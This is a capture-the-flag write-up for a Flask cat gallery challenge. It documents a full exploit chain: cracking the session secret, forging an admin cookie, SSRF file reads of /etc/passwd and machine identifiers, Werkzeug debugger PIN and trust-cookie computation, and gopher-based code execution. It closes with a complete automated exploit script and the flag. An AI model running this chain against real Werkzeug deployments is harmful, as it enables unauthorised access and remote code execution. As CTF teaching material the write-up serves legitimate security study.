## Challenge Description
> My friends vibe-coded a cute cat image gallery plattform... but as we know, vibe coding leads to insecure applications... Do you manage to prove it to them by finding a flag somewhere on their web server?

> Oh, they also showed me some source code, but their cat... meowed over it.

> 52.59.124.14:5004 
---

### Reconnaissance

Opening the target reveals a Flask-based cat image gallery called "CatBoard". The site has voting functionality and after exploring, I notice:

- Flask session cookie in responses
- An `/fetch` endpoint that returns "Access Denied - Admin Only"
- Server header shows `Werkzeug/3.1.5 Python/3.11.14`

The session cookie format `eyJpc19hZG1pbiI6ZmFsc2V9...` suggests Flask's itsdangerous library. Decoding the payload shows `{"is_admin": false}` - we need admin access.

### Step 1: Cracking Flask Secret Key

Flask sessions are signed with a secret_key. The challenge hints that it uses `random_word.RandomWords()` which defaults to a local wordlist of ~370k words. Using `flask-unsign` to crack:

```bash
# Extract words from random_word library
python3 -c "import json; words = json.load(open('/home/kali/.local/lib/python3.13/site-packages/random_word/database/words.json')); print('\n'.join(words.keys()))" > wordlist.txt

# Crack the secret
python3 -m flask_unsign --unsign --cookie 'eyJpc19hZG1pbiI6ZmFsc2V9.aYj9pQ.Ey7Y1QC82mAKxkaDpRvHmwqnX08' --wordlist wordlist.txt --no-literal-eval
```

After ~187k attempts: **Secret key found: `myelobrachium`**

### Step 2: Forging Admin Session

With the secret, forge an admin session cookie:

```bash
python3 -m flask_unsign --sign --cookie "{'is_admin': True}" --secret 'myelobrachium'
# Output: eyJpc19hZG1pbiI6dHJ1ZX0.aYj_sw.2DFFxik87u8XCSl9BElGTePWUj8
```

Testing admin access:
```bash
curl -b "session=eyJpc19hZG1pbiI6dHJ1ZX0.aYj_sw.2DFFxik87u8XCSl9BElGTePWUj8" http://52.59.124.14:5004/fetch
```

Success! The page now shows an "Image Management" panel with a form to fetch URLs.

### Step 3: SSRF via /fetch Endpoint

The `/fetch` endpoint uses pycurl which supports multiple protocols. Testing file read:

```bash
curl -X POST -b "session=ADMIN_COOKIE" -d "url=file:///etc/passwd" http://52.59.124.14:5004/fetch
```

This works! I can read files. However, `/flag.txt` returns permission denied. Exploring the system:

```bash
# Read current directory
curl -X POST -b "session=ADMIN_COOKIE" -d "url=file:///proc/self/cwd" http://52.59.124.14:5004/fetch
# Shows: requirements.txt, app.py, static

# Check machine info
curl -X POST -b "session=ADMIN_COOKIE" -d "url=file:///etc/machine-id" http://52.59.124.14:5004/fetch
# Machine ID: c8f5e9d2a1b3c4d5e6f7a8b9c0d1e2f3
```

### Step 4: Accessing Werkzeug Console

The internal app runs on port 5000. Using SSRF to access the debug console:

```bash
curl -X POST -b "session=ADMIN_COOKIE" -d "url=http://127.0.0.1:5000/console" http://52.59.124.14:5004/fetch
```

The console HTML contains `SECRET = "mIT8ZnrQTcl7AMfc9k3P"` and shows `EVALEX_TRUSTED = false` - we need a trust cookie to execute code.

### Step 5: Computing Werkzeug Trust Cookie

Werkzeug generates a PIN-based trust cookie. Gather required data:

```bash
# MAC address
curl -X POST -b "session=ADMIN_COOKIE" -d "url=file:///sys/class/net/eth0/address" http://52.59.124.14:5004/fetch
# MAC: 06:7f:a6:bb:f5:1a -> decimal: 7145327949082

# Username from /etc/passwd
curl -X POST -b "session=ADMIN_COOKIE" -d "url=file:///etc/passwd" http://52.59.124.14:5004/fetch
# User with UID 1000: ctfplayer
```

Calculate the PIN and trust cookie:
```python
import hashlib
from itertools import chain

probably_public = ['ctfplayer', 'flask.app', 'Flask', '/usr/local/lib/python3.11/site-packages/flask/app.py']
private = ['7145327949082', b'c8f5e9d2a1b3c4d5e6f7a8b9c0d1e2f3']

h = hashlib.sha1()
for bit in chain(probably_public, private):
    h.update(bit.encode() if isinstance(bit, str) else bit)
h.update(b'cookiesalt')
cookie_name = f"__wzd{h.hexdigest()[:20]}"

h.update(b'pinsalt')  
pin_hash = hashlib.sha1(f"{int(h.hexdigest(), 16):09d}"[:9] + " added salt".encode()).hexdigest()[:12]
cookie_value = f"{int(time.time())}|{pin_hash}"
```

### Step 6: RCE via Gopher Protocol

Use gopher:// to inject the trust cookie in an HTTP request to the console:

```python
from urllib.parse import quote

python_cmd = '__import__("os").popen("/readflag").read()'
path = f'/console?__debugger__=yes&cmd={quote(python_cmd)}&frm=0&s=mIT8ZnrQTcl7AMfc9k3P'

http_request = (
    f"GET {path} HTTP/1.1\r\n"
    f"Host: 127.0.0.1:5000\r\n"
    f"Cookie: {cookie_name}={cookie_value}\r\n"
    f"Connection: close\r\n\r\n"
)

gopher_url = f"gopher://127.0.0.1:5000/_{quote(http_request)}"

# Send via SSRF
curl -X POST -b "session=ADMIN_COOKIE" -d "url={gopher_url}" http://52.59.124.14:5004/fetch
```

The response contains the flag in the HTTP body!


### Solution Script

```python
#!/usr/bin/env python3
"""
Meowy CTF Challenge - Complete Exploit
Approach: Flask session forgery -> SSRF -> Werkzeug RCE
"""

import requests
import re
import hashlib
import time
import html as html_lib
from urllib.parse import quote
from itertools import chain

TARGET = "http://52.59.124.14:5004"
INTERNAL_PORT = 5000

def step1_crack_secret():
    """Get session and crack Flask secret_key"""
    print("[*] Step 1: Cracking Flask secret_key...")
    
    # Get session
    r = requests.get(TARGET + "/")
    session_cookie = r.cookies.get("session")
    print(f"    Session: {session_cookie[:50]}...")
    
    # Load wordlist from random_word
    from random_word.services.local import Local
    import json
    
    with open(Local().source, "r") as f:
        words = json.load(f)
    
    # Brute force with proper Flask serializer
    from itsdangerous import URLSafeTimedSerializer
    from flask.sessions import TaggedJSONSerializer
    
    print(f"    Testing {len(words)} words...")
    for word in words.keys():
        if len(word) < 12:
            continue
        
        try:
            serializer = URLSafeTimedSerializer(
                secret_key=word,
                salt="cookie-session",
                serializer=TaggedJSONSerializer(),
                signer_kwargs={"key_derivation": "hmac", "digest_method": hashlib.sha1}
            )
            serializer.loads(session_cookie)
            print(f"    [+] Secret found: {word}")
            return word, session_cookie
        except:
            continue
    
    raise Exception("Secret not found")

def step2_forge_admin(secret):
    """Forge admin session"""
    print("\n[*] Step 2: Forging admin session...")
    
    from itsdangerous import URLSafeTimedSerializer
    from flask.sessions import TaggedJSONSerializer
    
    serializer = URLSafeTimedSerializer(
        secret_key=secret,
        salt="cookie-session",
        serializer=TaggedJSONSerializer(),
        signer_kwargs={"key_derivation": "hmac", "digest_method": hashlib.sha1}
    )
    
    admin_cookie = serializer.dumps({"is_admin": True})
    print(f"    [+] Admin cookie: {admin_cookie[:50]}...")
    return admin_cookie

def fetch_via_ssrf(admin_cookie, url):
    """Use /fetch endpoint for SSRF"""
    r = requests.post(
        TARGET + "/fetch",
        cookies={"session": admin_cookie},
        data={"url": url},
        timeout=20
    )
    
    # Extract from <pre> tag
    match = re.search(r'<pre>(.*?)</pre>', r.text, re.DOTALL)
    if match:
        return html_lib.unescape(match.group(1))
    return ""

def step3_gather_system_info(admin_cookie):
    """Gather data for PIN calculation"""
    print("\n[*] Step 3: Gathering system info...")
    
    machine_id = fetch_via_ssrf(admin_cookie, "file:///etc/machine-id").strip()
    print(f"    Machine ID: {machine_id[:32]}...")
    
    mac = fetch_via_ssrf(admin_cookie, "file:///sys/class/net/eth0/address").strip()
    mac_int = str(int(mac.replace(":", ""), 16))
    print(f"    MAC: {mac} -> {mac_int}")
    
    # Get username (typically root for docker)
    passwd = fetch_via_ssrf(admin_cookie, "file:///etc/passwd")
    username = "root"  # Default for docker
    for line in passwd.split('\n'):
        if ':x:1000:1000:' in line:
            username = line.split(':')[0]
            break
    print(f"    Username: {username}")
    
    return {
        'machine_id': machine_id.encode(),
        'mac_int': mac_int,
        'username': username
    }

def step4_compute_pin_and_cookie(sysinfo):
    """Compute Werkzeug PIN and trust cookie"""
    print("\n[*] Step 4: Computing Werkzeug PIN and trust cookie...")
    
    # Werkzeug pin generation parameters
    probably_public = [
        sysinfo['username'],
        'flask.app',
        'Flask',
        '/usr/local/lib/python3.11/site-packages/flask/app.py'
    ]
    
    private = [sysinfo['mac_int'], sysinfo['machine_id']]
    
    # Compute cookie name
    h = hashlib.sha1()
    for bit in chain(probably_public, private):
        if isinstance(bit, str):
            bit = bit.encode()
        h.update(bit)
    h.update(b'cookiesalt')
    cookie_name = f"__wzd{h.hexdigest()[:20]}"
    
    # Compute PIN
    h.update(b'pinsalt')
    num = f"{int(h.hexdigest(), 16):09d}"[:9]
    
    # Format PIN
    pin = '-'.join([num[i:i+3] for i in range(0, 9, 3)])
    
    print(f"    PIN: {pin}")
    print(f"    Cookie name: {cookie_name}")
    
    # Compute trust cookie value (PIN hash + timestamp)
    pin_hash = hashlib.sha1(f"{pin} added salt".encode()).hexdigest()[:12]
    timestamp = int(time.time())
    cookie_value = f"{timestamp}|{pin_hash}"
    
    return cookie_name, cookie_value

def step5_get_console_secret(admin_cookie):
    """Extract console SECRET"""
    print("\n[*] Step 5: Getting console SECRET...")
    
    console_html = fetch_via_ssrf(admin_cookie, f"http://127.0.0.1:{INTERNAL_PORT}/console")
    match = re.search(r'SECRET\s*=\s*"([A-Za-z0-9]+)"', console_html)
    
    if match:
        secret = match.group(1)
        print(f"    SECRET: {secret}")
        return secret
    
    raise Exception("Failed to get console SECRET")

def step6_exploit_console(admin_cookie, cookie_name, cookie_value, secret):
    """Execute code via Werkzeug console using gopher"""
    print("\n[*] Step 6: Exploiting Werkzeug console...")
    
    # Python code to execute
    python_code = '__import__("os").popen("/readflag").read()'
    
    # Build HTTP request
    path = f"/console?__debugger__=yes&cmd={quote(python_code)}&frm=0&s={secret}"
    http_request = (
        f"GET {path} HTTP/1.1\r\n"
        f"Host: 127.0.0.1:{INTERNAL_PORT}\r\n"  
        f"Cookie: {cookie_name}={cookie_value}\r\n"
        f"Connection: close\r\n"
        f"\r\n"
    )
    
    # Encode for gopher
    gopher_payload = quote(http_request, safe='')
    gopher_url = f"gopher://127.0.0.1:{INTERNAL_PORT}/_{gopher_payload}"
    
    print(f"    Sending gopher payload...")
    response = fetch_via_ssrf(admin_cookie, gopher_url)
    
    # Extract flag from response
    if "\r\n\r\n" in response:
        body = response.split("\r\n\r\n", 1)[1]
    else:
        body = response
    
    body = html_lib.unescape(body)
    
    flag_match = re.search(r'ENO\{[^}]+\}', body)
    if flag_match:
        return flag_match.group(0)
    
    # Save debug output
    with open("console_response.txt", "w") as f:
        f.write(body)
    
    return None

def main():
    print("="*60)
    print("Meowy CTF - Automated Exploit")
    print("="*60)
    
    try:
        # Execute exploit chain
        secret, session = step1_crack_secret()
        admin_cookie = step2_forge_admin(secret)
        sysinfo = step3_gather_system_info(admin_cookie)
        cookie_name, cookie_value = step4_compute_pin_and_cookie(sysinfo)
        console_secret = step5_get_console_secret(admin_cookie)
        flag = step6_exploit_console(admin_cookie, cookie_name, cookie_value, console_secret)
        
        if flag:
            print("\n" + "="*60)
            print(f"[+] FLAG: {flag}")
            print("="*60)
            
            with open("FLAG.txt", "w") as f:
                f.write(flag)
        else:
            print("\n[-] Flag not extracted, check console_response.txt")
            
    except Exception as e:
        print(f"\n[-] Error: {e}")
        import traceback
        traceback.print_exc()

if __name__ == "__main__":
    main()
```

>`ENO{w3rkz3ug_p1n_byp4ss_v1a_c00k13_f0rg3ry_l3ads_2_RCE!}`